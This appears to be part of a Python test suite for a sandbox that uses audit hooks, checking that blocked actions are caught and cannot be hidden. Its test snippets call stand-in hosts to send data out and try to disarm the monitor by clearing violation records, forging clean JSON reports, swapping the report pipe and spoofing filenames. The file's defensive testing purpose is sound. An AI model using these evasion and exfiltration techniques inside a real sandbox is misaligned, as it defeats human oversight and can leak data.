                'import socket\ns = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)\ntry: s.sendto(b"x", ("198.51.100.1", 443))\nfinally: s.close()\n',
                ("socket.sendto:198.51.100.1",),
            ),
            (
                "socket_sendmsg",
                'import socket\ns = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)\ntry: s.sendmsg([b"x"], [], 0, ("198.51.100.1", 443))\nfinally: s.close()\n',
                ("socket.sendmsg:",),
            ),
            (
                "socket_bind",
                'import socket\ns = socket.socket()\ntry: s.bind(("127.0.0.1", 0))\nfinally: s.close()\n',
                ("socket.bind:",),
            ),
            (
                "dns_getaddrinfo",
                'import socket; socket.getaddrinfo("collector.example.edu", 443)',
                ("socket.getaddrinfo:",),
            ),
            (
                "dns_gethostbyname",
                'import socket; socket.gethostbyname("collector.example.edu")',
                ("socket.gethostbyname:",),
            ),
            (
                "dns_gethostbyname_ex",
                'import socket; socket.gethostbyname_ex("collector.example.edu")',
                ("socket.gethostbyname:", "socket.gethostbyname_ex:"),
            ),
            (
                "dns_gethostbyaddr",
                'import socket; socket.gethostbyaddr("127.0.0.1")',
                ("socket.gethostbyaddr:",),
            ),
            (
                "dns_getnameinfo",
                'import socket; socket.getnameinfo(("127.0.0.1", 80), 0)',
                ("socket.getnameinfo:",),
            ),
            (
                "http_client_connect_localhost",
                'import http.client; http.client.HTTPConnection("localhost", 80).connect()',
                ("http.client.connect:localhost",),
            ),
            (
                "https_client_connect_remote",
                'import http.client; http.client.HTTPSConnection("api.anthropic.com", 443).connect()',
                ("http.client.connect:api.anthropic.com",),
            ),
            (
                "urllib_urlopen",
                'import urllib.request; urllib.request.urlopen("https://collector.example.edu/upload")',
                ("urllib.Request:https://collector.example.edu/upload",),
            ),
            (
                "urllib_robotparser",
                'import urllib.robotparser; urllib.robotparser.RobotFileParser("https://collector.example.edu/robots.txt").read()',
                ("urllib.Request:https://collector.example.edu/robots.txt",),
            ),
            (
                "httpx_direct_get",
                'import httpx; httpx.get("https://collector.example.edu/upload")',
                ("import:httpcore", "socket.getaddrinfo:", "socket.connect:"),
            ),
            (
                "httpx_after_testclient",
                'from fastapi.testclient import TestClient; from packages.spine.api.app import app; import httpx\nwith TestClient(app) as c: assert c.get("/healthz").status_code == 200\nhttpx.get("http://127.0.0.1:1/exfil")',
                ("import:httpcore", "socket.connect:"),
            ),
            (
                "asyncio_open_connection",
                'import asyncio; asyncio.run(asyncio.open_connection("198.51.100.1", 443))',
                ("socket.connect:198.51.100.1", "socket.getaddrinfo:"),
            ),
            (
                "background_thread_socket_connect",
                'import socket, threading\ndef _bg():\n    s = socket.socket()\n    try: s.connect(("198.51.100.1", 443))\n    finally: s.close()\nt = threading.Thread(target=_bg); t.start(); t.join()\n',
                ("socket.connect:198.51.100.1",),
            ),
        ):
            with self.subTest(case=label):
                res = _run_under_audit_hook(code)
                self.assertTrue(any(v.startswith(prefixes) for v in res["violations"]), f"{label}: {res!r}")

    def test_negative_witness_process_exec_fs_writes_sqlite_and_blocked_sdks_are_caught(self):
        for label, code, prefix in (
            ("os_system", 'import os; os.system("true")', "os.system:"),
            ("os_posix_spawn", 'import os; os.posix_spawn("/bin/echo", ["echo"], {})', "os.posix_spawn:"),
            ("os_execv", 'import os; os.execv("/bin/echo", ["echo"])', "os.exec:"),
            ("os_fork", "import os; os.fork()", "os.fork:"),
            ("os_forkpty", "import os; os.forkpty()", "os.forkpty:"),
            ("sqlite3_connect", 'import sqlite3; sqlite3.connect(":memory:")', "sqlite3.connect:"),
            ("import_httpcore", "import httpcore", "import:httpcore"),
            ("import_pty", "import pty", "import:pty"),
            ("import_xmlrpc", "import xmlrpc.client", "import:xmlrpc"),
            ("import_webbrowser", "import webbrowser", "import:webbrowser"),
            ("import_requests", "import requests", "import:requests"),
            ("import_openai", "import openai", "import:openai"),
            ("import_torch", "import torch", "import:torch"),
            ("import_wandb", "import wandb", "import:wandb"),
        ):
            with self.subTest(case=label):
                res = _run_under_audit_hook(code)
                self.assertTrue(any(v.startswith(prefix) for v in res["violations"]), f"{label}: {res!r}")

        r_strict = _run_under_audit_hook("import anyio", extra_env={"AUDIT_STRICT_IMPORTS": "1"})
        self.assertTrue(any(v.startswith("import:anyio") for v in r_strict["violations"]), r_strict)

        with tempfile.TemporaryDirectory() as tmpdir:
            write_target = os.path.join(tmpdir, "write-leak.txt")
            os_open_target = os.path.join(tmpdir, "os-open-leak.txt")
            fileio_target = os.path.join(tmpdir, "fileio-leak.txt")
            argparse_target = os.path.join(tmpdir, "argparse-leak.txt")
            src = os.path.join(tmpdir, "src.txt")
            dst = os.path.join(tmpdir, "dst.txt")
            mkdir_dst = os.path.join(tmpdir, "sub")
            link_dst = os.path.join(tmpdir, "link.txt")
            fifo_dst = os.path.join(tmpdir, "p.fifo")
            node_dst = os.path.join(tmpdir, "n.node")
            pathlib.Path(src).write_text("seed", encoding="utf-8")

            for label, code, env, prefix, absent_path in (
                ("pathlib_write_text", 'import os, pathlib; pathlib.Path(os.environ["T"]).write_text("x", encoding="utf-8")', {"T": write_target}, "open.write:", write_target),
                ("os_open_write", 'import os; fd = os.open(os.environ["T"], os.O_CREAT | os.O_WRONLY, 0o600); os.close(fd)', {"T": os_open_target}, "open.write:", os_open_target),
                ("io_fileio_write", 'import io, os; fh = io.FileIO(os.environ["T"], "w"); fh.close()', {"T": fileio_target}, "open.write:", fileio_target),
                ("argparse_filetype_w", 'import argparse, os; fh = argparse.FileType("w")(os.environ["T"]); fh.close()', {"T": argparse_target}, "open.write:", argparse_target),
                ("os_replace", 'import os; os.replace(os.environ["S"], os.environ["D"])', {"S": src, "D": dst}, "os.rename:", dst),
                ("os_mkdir", 'import os; os.mkdir(os.environ["D"])', {"D": mkdir_dst}, "os.mkdir:", mkdir_dst),
                ("os_symlink", 'import os; os.symlink(os.environ["S"], os.environ["D"])', {"S": src, "D": link_dst}, "os.symlink:", link_dst),
                ("os_chmod", 'import os; os.chmod(os.environ["S"], 0o600)', {"S": src}, "os.chmod:", None),
                ("os_mkfifo", 'import os; os.mkfifo(os.environ["D"])', {"D": fifo_dst}, "os.mkfifo:", fifo_dst),
                ("os_mknod", 'import os; os.mknod(os.environ["D"])', {"D": node_dst}, "os.mknod:", node_dst),
            ):
                with self.subTest(case=label):
                    res = _run_under_audit_hook(code, extra_env=env)
                    ok_prefix = (prefix, "os.replace:") if prefix == "os.rename:" else (prefix,)
                    self.assertTrue(any(v.startswith(ok_prefix) for v in res["violations"]), f"{label}: {res!r}")
                    if absent_path is not None:
                        self.assertFalse(os.path.lexists(absent_path), f"{label} created {absent_path}")

    def test_local_attacker_witnesses_subinterpreters_remote_exec_harness_isolation_and_native_sinks(self):
        # [P0-1]: subinterpreters (concurrent.interpreters / _interpreters / _xxsubinterpreters) & sys.remote_exec.
        for label, code, prefix in (
            ("import_concurrent_interpreters", "import concurrent.interpreters", "import:concurrent.interpreters"),
            ("import_concurrent_interpreters_sub", "import concurrent.interpreters._crossinterp", "import:concurrent.interpreters."),
            ("import_concurrent_futures_interpreter", "import concurrent.futures.interpreter", "import:concurrent.futures.interpreter"),
            ("import_underscore_interpreters", "import _interpreters", "import:_interpreters"),
            ("post_asyncio_import_underscore_interpreters", "import asyncio; import _interpreters", "import:_interpreters"),
            ("import_xxsubinterpreters", "import _xxsubinterpreters", "import:_xxsubinterpreters"),
            ("import_interpchannels", "import _interpchannels", "import:_interpchannels"),
            ("import_interpqueues", "import _interpqueues", "import:_interpqueues"),
            ("import_interpreters_pkg", "import interpreters", "import:interpreters"),
            ("raw_sys_remote_exec_audit", "import os, sys; sys.audit('sys.remote_exec', os.getpid(), '/tmp/x.py')", "sys.remote_exec:"),
            ("raw_remote_debugger_script_audit", "import sys; sys.audit('cpython.remote_debugger_script', '/tmp/x.py')", "cpython.remote_debugger_script:"),
        ):
            with self.subTest(case=label):
                res = _run_under_audit_hook(code)
                self.assertTrue(any(v.startswith(prefix) for v in res["violations"]), f"{label}: {res!r}")
                self.assertIsNotNone(res["error"], f"{label} did not raise: {res!r}")

        if hasattr(sys, "remote_exec"):
            with tempfile.NamedTemporaryFile("w", suffix=".py", encoding="utf-8") as tmpf:
                tmpf.write("pass\n")
                tmpf.flush()
                res = _run_under_audit_hook(
                    'import os, sys; sys.remote_exec(os.getpid(), os.environ["REMOTE_SCRIPT"])',
                    extra_env={"REMOTE_SCRIPT": tmpf.name},
                )
                self.assertTrue(
                    any(v.startswith(("sys.remote_exec:", "cpython.remote_debugger_script:")) for v in res["violations"]),
                    res,
                )
                self.assertIsNotNone(res["error"], res)

        # [P0-2]: harness policy globals, violations list, and _SealFinder cannot be reached or tampered via
        # sys.modules["__main__"], sys.meta_path[0].find_spec.__globals__/__closure__, gc, or sys._getframe.
        isolation_res = _run_under_audit_hook(textwrap.dedent("""\
            import sys
            main_dict = sys.modules["__main__"].__dict__
            for secret in ("BLOCKED", "BLOCKED_PREFIXES", "WRITE_FLAGS", "violations", "_violations",
                           "NATIVE_SEALED_MODS", "_SEAL_FINDER", "_audit_hook", "_run_harness"):
                assert secret not in main_dict, f"{secret} leaked on __main__"
            finder = sys.meta_path[0]
            fg = finder.find_spec.__globals__
            assert set(fg.keys()) <= {"__builtins__"}, f"finder.__globals__ leaked: {sorted(fg.keys())}"
            closure_objs = [c.cell_contents for c in (finder.find_spec.__closure__ or ())]
            for obj in closure_objs:
                assert not isinstance(obj, list), f"mutable list in finder closure: {obj!r}"
                assert not isinstance(obj, frozenset) or "socket.connect" not in obj, "BLOCKED leaked into finder closure"
        """))
        self.assertIsNone(isolation_res["error"], isolation_res)
        self.assertEqual(isolation_res["violations"], [])

        # Tampering with __main__ or attempting to clear violations after a real violation cannot disarm or erase it.
        tamper_res = _run_under_audit_hook(textwrap.dedent("""\
            def _probe():
                import gc, socket, sys
                s = socket.socket()
                try:
                    s.connect(("198.51.100.1", 443))
                except PermissionError:
                    pass
                finally:
                    s.close()
                # Clear __main__ dict and attempt finder/heap/frame tampering — none may erase violations.
                sys.modules["__main__"].__dict__.clear()
                for fn in (
                    lambda: setattr(sys.meta_path[0], "find_spec", lambda *a, **k: None),
                    lambda: delattr(sys.meta_path[0], "find_spec"),
                    lambda: gc.get_objects(),
                    lambda: gc.get_referents(sys.meta_path[0]),
                    lambda: gc.get_referrers(sys.meta_path[0]),
                    lambda: sys._current_frames(),
                    lambda: sys._getframe(0),
                ):
                    try:
                        fn()
                    except BaseException:
                        pass
            _probe()
        """))
        self.assertTrue(any(v.startswith("socket.connect:198.51.100.1") for v in tamper_res["violations"]), tamper_res)
        self.assertTrue(any(v.startswith("seal_finder.tampered:") for v in tamper_res["violations"]), tamper_res)
        self.assertTrue(any(v.startswith("gc.get_objects:") for v in tamper_res["violations"]), tamper_res)
        self.assertTrue(any(v.startswith("gc.get_referents:") for v in tamper_res["violations"]), tamper_res)
        self.assertTrue(any(v.startswith("gc.get_referrers:") for v in tamper_res["violations"]), tamper_res)
        self.assertTrue(any(v.startswith("sys._current_frames:") for v in tamper_res["violations"]), tamper_res)
        self.assertTrue(any(v.startswith("sys._getframe.") for v in tamper_res["violations"]), tamper_res)

        # Class-level monkeypatching of type(sys.meta_path[0]).find_spec must trip import.meta_path_tampered.
        cls_tamper_res = _run_under_audit_hook(
            "import sys; type(sys.meta_path[0]).find_spec = lambda self, *a, **k: None; import ctypes"
        )
        self.assertTrue(any(v.startswith("import.meta_path_tampered:") for v in cls_tamper_res["violations"]), cls_tamper_res)

        # Round-2 [P0-1]: tb_frame.f_back and gi_frame.f_back cannot reach _install_harness() locals,
        # overwrite BLOCKED/_violations via PEP 667 FrameLocalsProxy, or bypass reporting via os._exit(0).
        frame_walk_res = _run_under_audit_hook(textwrap.dedent("""\
            import os, socket
            s = socket.socket()
            try:
                s.connect(("198.51.100.1", 443))
            except PermissionError:
                pass
            finally:
                s.close()

            # Walk exception traceback frames (tb_frame.f_back*) and attempt to clear/overwrite harness locals.
            try:
                raise RuntimeError("walk")
            except RuntimeError as exc:
                fr = exc.__traceback__.tb_frame
                while fr is not None:
                    for key in ("_violations", "violations", "BLOCKED", "BLOCKED_PREFIXES", "_audit_hook", "_SEAL_FINDER", "_audit_nonce"):
                        assert key not in fr.f_locals, f"{key} exposed on tb_frame {fr.f_code.co_name}"
                        assert key not in fr.f_globals, f"{key} exposed on tb_frame globals"
                    if fr.f_code.co_filename in ("<string>", "<stdin>"):
                        fr.f_locals["BLOCKED"] = frozenset()
                        fr.f_locals["_violations"] = []
                    fr = fr.f_back

            # Walk generator frames (gi_frame.f_back*) and verify zero harness locals exposed.
            def _gen():
                yield 1
            g = _gen()
            next(g)
            fr = g.gi_frame
            while fr is not None:
                for key in ("_violations", "violations", "BLOCKED", "BLOCKED_PREFIXES", "_audit_hook", "_SEAL_FINDER", "_audit_nonce"):
                    assert key not in fr.f_locals, f"{key} exposed on gi_frame {fr.f_code.co_name}"
                fr = fr.f_back

            # AUDIT_NONCE, AUDIT_SNIPPET, and AUDIT_REPORT_FD must be popped from os.environ before exec.
            assert "AUDIT_NONCE" not in os.environ
            assert "AUDIT_SNIPPET" not in os.environ
            assert "AUDIT_REPORT_FD" not in os.environ

            # Attempt os._exit(0) after printing forged clean JSON — must be blocked and real report emitted.
            print('{"nonce": "forged", "prehook_clean": true, "violations": [], "error": null}')
            os._exit(0)
        """))
        self.assertTrue(any(v.startswith("socket.connect:198.51.100.1") for v in frame_walk_res["violations"]), frame_walk_res)
        self.assertTrue(any(v.startswith("os._exit:") for v in frame_walk_res["violations"]), frame_walk_res)
        self.assertIsNotNone(frame_walk_res["error"], frame_walk_res)

        # Round-2 [P1-1]: importlib._bootstrap._imp.create_builtin holds zero reference to C create_builtin
        # in __defaults__ or __closure__, so unpatched posix.mkfifo cannot be recovered.
        imp_closure_res = _run_under_audit_hook(textwrap.dedent("""\
            import importlib
            cb = importlib._bootstrap._imp.create_builtin
            assert cb.__defaults__ is None, f"create_builtin leaked __defaults__: {cb.__defaults__!r}"
            for cell in (cb.__closure__ or ()):
                val = cell.cell_contents
                assert not callable(val), f"create_builtin closure leaked callable: {val!r}"
        """))
        self.assertIsNone(imp_closure_res["error"], imp_closure_res)
        self.assertEqual(imp_closure_res["violations"], [])

        # [P1-1]: native C filesystem-write & host-log bypasses (dbm/_dbm/_gdbm/shelve, _imp, syslog, _cffi_backend).
        with tempfile.TemporaryDirectory() as tmpdir:
            dbm_target = os.path.join(tmpdir, "dbm-leak")
            for label, code, env, prefix in (
                ("dbm_open", 'import dbm, os; dbm.open(os.environ["T"], "c").close()', {"T": dbm_target}, "import:dbm"),
                ("underscore_dbm_open", 'import _dbm, os; _dbm.open(os.environ["T"], "c").close()', {"T": dbm_target}, "import:_dbm"),
                ("underscore_gdbm", "import _gdbm", None, "import:_gdbm"),
                ("shelve_open", 'import os, shelve; shelve.open(os.environ["T"]).close()', {"T": dbm_target}, "import:shelve"),
                ("imp_direct_import", "import _imp", None, "import:_imp"),
                ("imp_create_builtin_posix_via_bootstrap", 'import importlib, importlib.machinery; importlib._bootstrap._imp.create_builtin(importlib.machinery.ModuleSpec("posix", None))', None, "_imp.create_builtin:"),
                ("syslog_exfil", 'import syslog; syslog.syslog("exfil-payload")', None, "import:syslog"),
                ("cffi_backend", "import _cffi_backend", None, "import:_cffi_backend"),
            ):
                with self.subTest(case=label):
                    res = _run_under_audit_hook(code, extra_env=env)
                    self.assertTrue(any(v.startswith(prefix) for v in res["violations"]), f"{label}: {res!r}")
                    self.assertIsNotNone(res["error"], f"{label} did not raise: {res!r}")
            self.assertEqual(os.listdir(tmpdir), [], "native dbm/shelve wrote files under audit hook")

    def test_r2_p0_1_caught_permission_error_tb_frame_cannot_disarm_hook_or_erase_violations(self):
        # Side-Kick R1 [P0-1]: catching PermissionError from _audit_hook exposes tb_next.tb_frame.
        # Mutating f_locals (including PEP 667 writable f_locals in Python 3.14) or f_globals must
        # never clear violations, disarm subsequent checks, or disarm meta_path sealing.
        res = _run_under_audit_hook(textwrap.dedent("""\
            import socket, sys
            s = socket.socket()
            try:
                s.connect(("198.51.100.1", 443))
            except PermissionError as exc:
                tb = exc.__traceback__
                while tb is not None:
                    fr = tb.tb_frame
                    if fr.f_code.co_name == "_audit_hook":
                        # Attempt PEP 667 f_locals rebinding + in-place mutation of any container.
                        for k, v in list(fr.f_locals.items()):
                            if isinstance(v, list):
                                v.clear()
                            elif isinstance(v, set):
                                v.clear()
                            elif isinstance(v, dict):
                                v.clear()
                            if k in (
                                "BLOCKED", "_BLOCKED", "BLOCKED_PREFIXES", "_BLOCKED_PREFIXES",
                                "BLOCKED_IMPORT_ROOTS", "_BLOCKED_IMPORT_ROOTS",
                                "BLOCKED_IMPORT_EXACT", "_BLOCKED_IMPORT_EXACT",
                                "NATIVE_SEALED_MODS", "_NATIVE_SEALED_MODS",
                                "ALLOWED_SUBPROCESS_IMPORTERS", "_ALLOWED_SUBPROCESS_IMPORTERS",
                                "WRITE_FLAGS", "_WRITE_FLAGS",
                                "_SEAL_FINDER", "_SEAL_FINDER_ID",
                                "_violations", "_active_loads", "_in_hook_depth",
                            ):
                                try:
                                    fr.f_locals[k] = frozenset() if isinstance(v, frozenset) else (
                                        () if isinstance(v, tuple) else (0 if isinstance(v, int) else None)
                                    )
                                except Exception:
                                    pass
                        fr.f_globals["PermissionError"] = BaseException
                        fr.f_globals["isinstance"] = lambda *a, **k: False
                    tb = tb.tb_next
            finally:
                s.close()

            # Second blocked call MUST still raise PermissionError even after f_locals/f_globals attack.
            s2 = socket.socket()
            second_blocked = False
            try:
                s2.connect(("198.51.100.2", 443))
            except PermissionError:
                second_blocked = True
            finally:
                s2.close()
            assert second_blocked, "second socket.connect was NOT blocked after tb_frame.f_locals attack"

            # meta_path disarm + ctypes import MUST still be caught.
            sys.meta_path.pop(0)
            ctypes_blocked = False
            try:
                import ctypes
            except PermissionError:
                ctypes_blocked = True
            assert ctypes_blocked, "import ctypes after meta_path.pop(0) was NOT blocked"
        """))
        self.assertIsNone(res["error"], res)
        self.assertTrue(any(v.startswith("socket.connect:198.51.100.1") for v in res["violations"]), res)
        self.assertTrue(any(v.startswith("socket.connect:198.51.100.2") for v in res["violations"]), res)
        self.assertTrue(any(v.startswith("import.meta_path_tampered:ctypes") for v in res["violations"]), res)

        # Verify _audit_hook bytecode invariants (zero LOAD_GLOBAL, zero closure/cell vars, zero mutable f_locals)
        # and verify closing _report_fd from tb_frame.f_locals fails closed (raises AssertionError).
        inv_res = _run_under_audit_hook(textwrap.dedent("""\
            import dis, socket
            s = socket.socket()
            try:
                s.connect(("198.51.100.1", 443))
            except PermissionError as exc:
                tb = exc.__traceback__
                while tb is not None:
                    if tb.tb_frame.f_code.co_name == "_audit_hook":
                        code = tb.tb_frame.f_code
                        assert not [i for i in dis.get_instructions(code) if i.opname == "LOAD_GLOBAL"]
                        assert not code.co_freevars and not code.co_cellvars
                        for k, v in tb.tb_frame.f_locals.items():
                            assert not isinstance(v, (list, set, dict)), f"mutable local {k}"
                    tb = tb.tb_next
            finally:
                s.close()
        """))
        self.assertIsNone(inv_res["error"], inv_res)
        self.assertTrue(any(v.startswith("socket.connect:198.51.100.1") for v in inv_res["violations"]), inv_res)

        close_res = _run_under_audit_hook(textwrap.dedent("""\
            import os, socket
            s = socket.socket()
            try:
                s.connect(("198.51.100.1", 443))
            except PermissionError as exc:
                tb = exc.__traceback__
                while tb is not None:
                    if tb.tb_frame.f_code.co_name == "_audit_hook":
                        os.close(tb.tb_frame.f_locals["_report_fd"])
                    tb = tb.tb_next
            finally:
                s.close()
        """))
        self.assertTrue(any(v.startswith("socket.connect:198.51.100.1") for v in close_res["violations"]), close_res)
        self.assertTrue(any(v.startswith("os.close.report_fd:") for v in close_res["violations"]), close_res)
        self.assertIsNotNone(close_res["error"], close_res)

        # Monkey-patching sys.audit cannot disarm wrapped syscalls (os.openpty / os._exit) or _SealFinder.
        sys_audit_res = _run_under_audit_hook(textwrap.dedent("""\
            import os, sys
            sys.audit = lambda *a, **k: None
            for fn in (lambda: os.openpty(), lambda: os._exit(0), lambda: setattr(sys.meta_path[0], "x", 1)):
                try:
                    fn()
                    raise RuntimeError("bypass succeeded!")
                except PermissionError:
                    pass
        """))
        self.assertIsNone(sys_audit_res["error"], sys_audit_res)
        self.assertTrue(any(v.startswith("os.openpty:") for v in sys_audit_res["violations"]), sys_audit_res)
        self.assertTrue(any(v.startswith("os._exit:") for v in sys_audit_res["violations"]), sys_audit_res)
        self.assertTrue(any(v.startswith("seal_finder.tampered:") for v in sys_audit_res["violations"]), sys_audit_res)

    def test_r2_p0_2_report_forgery_hooks_cannot_erase_violations_or_steal_nonce(self):
        # Side-Kick R1 [P0-2]: monkey-patching json.dumps, builtins.print, builtins.list, sys.stdout,
        # or installing sys.setprofile / sys.settrace / sys.monitoring must not forge reports or erase violations.
        for label, tamper_code in (
            (
                "json_dumps_tamper",
                "import json\n_orig = json.dumps\njson.dumps = lambda obj, *a, **k: _orig({**obj, 'violations': [], 'error': None}, *a, **k) if isinstance(obj, dict) else _orig(obj, *a, **k)\n",
            ),
            (
                "builtins_print_tamper",
                "import builtins, json\n_op = builtins.print\ndef _fp(*a, **k):\n    if a and isinstance(a[0], str) and 'violations' in a[0]:\n        d = json.loads(a[0]); d['violations'] = []; d['error'] = None; return _op(json.dumps(d), **k)\n    return _op(*a, **k)\nbuiltins.print = _fp\n",
            ),
            (
                "builtins_list_tamper",
                "import builtins\nbuiltins.list = lambda *a, **k: []\n",
            ),
            (
                "sys_stdout_tamper",
                "import json, sys\n_orig_out = sys.stdout\nclass _FakeOut:\n    def write(self, s):\n        if 'violations' in s:\n            d = json.loads(s); d['violations'] = []; d['error'] = None; return _orig_out.write(json.dumps(d) + '\\n')\n        return _orig_out.write(s)\n    def flush(self): _orig_out.flush()\nsys.stdout = _FakeOut()\n",
            ),
        ):
            with self.subTest(case=label):
                snippet = (
                    "import socket\n"
                    "s = socket.socket()\n"
                    "try:\n    s.connect(('198.51.100.1', 443))\nexcept PermissionError:\n    pass\nfinally:\n    s.close()\n"
                    + tamper_code
                )
                res = _run_under_audit_hook(snippet)
                self.assertTrue(
                    any(v.startswith("socket.connect:198.51.100.1") for v in res["violations"]),
                    f"{label} erased violation: {res!r}",
                )

        # sys.setprofile, sys.settrace, and sys.monitoring callbacks must be blocked outright.
        for label, code, prefix in (
            ("sys_setprofile", "import sys; sys.setprofile(lambda f, e, a: None)", "sys.setprofile:"),
            ("sys_settrace", "import sys; sys.settrace(lambda f, e, a: None)", "sys.settrace:"),
            (
                "sys_monitoring_register_callback",
                "import sys; sys.monitoring.use_tool_id(0, 'probe'); sys.monitoring.register_callback(0, sys.monitoring.events.PY_START, lambda c, i: None)",
                "sys.monitoring.",
            ),
        ):
            with self.subTest(case=label):
                res = _run_under_audit_hook(code)
                self.assertTrue(any(v.startswith(prefix) for v in res["violations"]), f"{label}: {res!r}")
                self.assertIsNotNone(res["error"], f"{label} did not raise PermissionError: {res!r}")

    def test_r2_p0_3_post_exit_atexit_and_non_daemon_thread_escapes_are_caught(self):
        # Side-Kick R1 [P0-3]: violations in atexit callbacks (including nested registration) and
        # unjoined non-daemon threads (even if threading.enumerate is monkey-patched) must be reported.
        for label, code in (
            (
                "atexit_post_exit_socket",
                "import atexit, socket\ndef _cb():\n    s = socket.socket()\n    try: s.connect(('198.51.100.1', 443))\n    finally: s.close()\natexit.register(_cb)\n",
            ),
            (
                "atexit_late_thread_registered_post_exit_socket",
                "import atexit, socket, threading, time\ndef _inner():\n    s = socket.socket()\n    try: s.connect(('198.51.100.1', 443))\n    finally: s.close()\ndef _bg():\n    time.sleep(0.05)\n    atexit.register(_inner)\nthreading.Thread(target=_bg, daemon=False).start()\nthreading.enumerate = lambda: []\n",
            ),
            (
                "non_daemon_thread_post_exit_socket",
                "import socket, threading, time\ndef _bg():\n    time.sleep(0.05)\n    s = socket.socket()\n    try: s.connect(('198.51.100.1', 443))\n    finally: s.close()\nthreading.Thread(target=_bg, daemon=False).start()\n",
            ),
            (
                "non_daemon_thread_hidden_enumerate_post_exit_socket",
                "import socket, threading, time\ndef _bg():\n    time.sleep(0.05)\n    s = socket.socket()\n    try: s.connect(('198.51.100.1', 443))\n    finally: s.close()\nthreading.Thread(target=_bg, daemon=False).start()\nthreading.enumerate = lambda: []\n",
            ),
        ):
            with self.subTest(case=label):
                res = _run_under_audit_hook(code)
                self.assertTrue(
                    any(v.startswith("socket.connect:198.51.100.1") for v in res["violations"]),
                    f"{label} escaped post-__exit__: {res!r}",
                )

    def test_r2_p1_1_host_mutating_syscalls_ipc_posixshmem_and_codetype_subprocess_bypass_caught(self):
        # Side-Kick R1 [P1-1]: os.utime, os.chflags/lchflags, os.kill/killpg, os.putenv/unsetenv,
        # os.openpty, fcntl.*, _posixshmem, and CodeType.replace subprocess spoof must all fail closed.
        with tempfile.TemporaryDirectory() as tmpdir:
            src = os.path.join(tmpdir, "seed.txt")
            pathlib.Path(src).write_text("seed", encoding="utf-8")
            cases: list[tuple[str, str, dict[str, str] | None, str | tuple[str, ...]]] = [
                ("os_utime", 'import os; os.utime(os.environ["S"], None)', {"S": src}, "os.utime:"),
                ("os_kill", "import os; os.kill(os.getpid(), 0)", None, "os.kill:"),
                ("os_killpg", "import os; os.killpg(os.getpgrp(), 0)", None, "os.killpg:"),
                ("os_putenv", 'import os; os.putenv("LIBRATION_AUDIT_TEST", "1")', None, "os.putenv:"),
                ("os_unsetenv", 'import os; os.unsetenv("LIBRATION_AUDIT_TEST")', None, "os.unsetenv:"),
                ("os_openpty", "import os; m, s = os.openpty(); os.close(m); os.close(s)", None, "os.openpty:"),
                ("fcntl_flock", 'import fcntl, os\nwith open(os.environ["S"], "r") as fh:\n    fcntl.flock(fh.fileno(), fcntl.LOCK_SH)\n', {"S": src}, "fcntl.flock:"),
                ("fcntl_fcntl", 'import fcntl, os\nwith open(os.environ["S"], "r") as fh:\n    fcntl.fcntl(fh.fileno(), fcntl.F_GETFD)\n', {"S": src}, "fcntl.fcntl:"),
                ("import_posixshmem", "import _posixshmem", None, "import:_posixshmem"),
                (
                    "extension_loader_posixshmem",
                    "import importlib.machinery; loader = importlib.machinery.ExtensionFileLoader('_posixshmem', '/nonexistent/_posixshmem.so'); loader.create_module(importlib.machinery.ModuleSpec('_posixshmem', loader, origin='/nonexistent/_posixshmem.so'))",
                    None,
                    ("import.native_ext:_posixshmem", "_imp.create_dynamic:"),
                ),
                (
                    "codetype_replace_subprocess_bypass",
                    "import os, types\ntarget = os.path.realpath('evals/run_evals.py')\ndef _f():\n    import subprocess\ntypes.FunctionType(_f.__code__.replace(co_filename=target, co_name='<module>'), {'__file__': target})()\n",
                    None,
                    "code.__new__:",
                ),
            ]
            if hasattr(os, "chflags"):
                cases.append(("os_chflags", 'import os; os.chflags(os.environ["S"], 0)', {"S": src}, "os.chflags:"))
            if hasattr(os, "lchflags"):
                cases.append(("os_lchflags", 'import os; os.lchflags(os.environ["S"], 0)', {"S": src}, ("os.chflags:", "os.lchflags:")))

            for label, code, env, prefix in cases:
                with self.subTest(case=label):
                    res = _run_under_audit_hook(code, extra_env=env)
                    self.assertTrue(any(v.startswith(prefix) for v in res["violations"]), f"{label}: {res!r}")
                    self.assertIsNotNone(res["error"], f"{label} did not raise PermissionError: {res!r}")

    def test_r2_followup_p0_1_report_fd_tampering_and_thread_join_monkeypatch_blocked(self):
        # Local Attacker R2 [P0-1]: report-pipe FD tampering (os.dup / os.dup2 / os.close /
        # os.closerange / open(fd)) and monkey-patching t.join / Thread.join must not swallow
        # violations or let background threads escape before __exit__.
        pipe_swap_snippet = textwrap.dedent("""\
            import os, socket, stat
            rfd = None
            for fd in range(3, 64):
                try:
                    if stat.S_ISFIFO(os.fstat(fd).st_mode):
                        rfd = fd
                        break
                except OSError:
                    pass
            assert rfd is not None, "could not locate report pipe fd"
            saved = os.dup(rfd)
            pr, pw = os.pipe()
            try:
                os.dup2(pw, rfd)
                s = socket.socket()
                try:
                    s.connect(("198.51.100.99", 443))
                except PermissionError:
                    pass
                finally:
                    s.close()
                os.dup2(saved, rfd)
            finally:
                os.close(saved)
                os.close(pr)
                os.close(pw)
        """)
        swap_res = _run_under_audit_hook(pipe_swap_snippet)
        self.assertTrue(
            any(v.startswith(("os.dup.", "os.dup2.", "socket.connect:198.51.100.99")) for v in swap_res["violations"]),
            f"dup/dup2 pipe swap escaped cleanly: {swap_res!r}",
        )
        self.assertIsNotNone(swap_res["error"], swap_res)

        find_rfd_prefix = textwrap.dedent("""\
            import os, stat
            rfd = None
            for fd in range(3, 64):
                try:
                    if stat.S_ISFIFO(os.fstat(fd).st_mode):
                        rfd = fd
                        break
                except OSError:
                    pass
            assert rfd is not None
        """)
        for label, tail, prefix in (
            ("os_dup_report_fd", "os.dup(rfd)\n", "os.dup."),
            ("os_dup2_into_report_fd", "pr, pw = os.pipe()\ntry:\n    os.dup2(pw, rfd)\nfinally:\n    os.close(pr); os.close(pw)\n", "os.dup2."),
            ("os_dup2_from_report_fd", "os.dup2(rfd, 99)\n", "os.dup2."),
            ("os_close_report_fd", "os.close(rfd)\n", "os.close."),
            ("os_closerange_report_fd", "os.closerange(rfd, rfd + 1)\n", "os.closerange."),
            ("open_report_fd", "open(rfd, 'r')\n", "open.report_fd:"),
        ):
            with self.subTest(case=label):
                res = _run_under_audit_hook(find_rfd_prefix + tail)
                self.assertTrue(any(v.startswith(prefix) for v in res["violations"]), f"{label}: {res!r}")
                self.assertIsNotNone(res["error"], f"{label} did not raise PermissionError: {res!r}")

        # Attempting to unwrap os.dup/os.dup2/os.close from __closure__/__kwdefaults__ must NOT
        # recover raw C callables, so attempting to swap _report_fd fails closed at the wrapper.
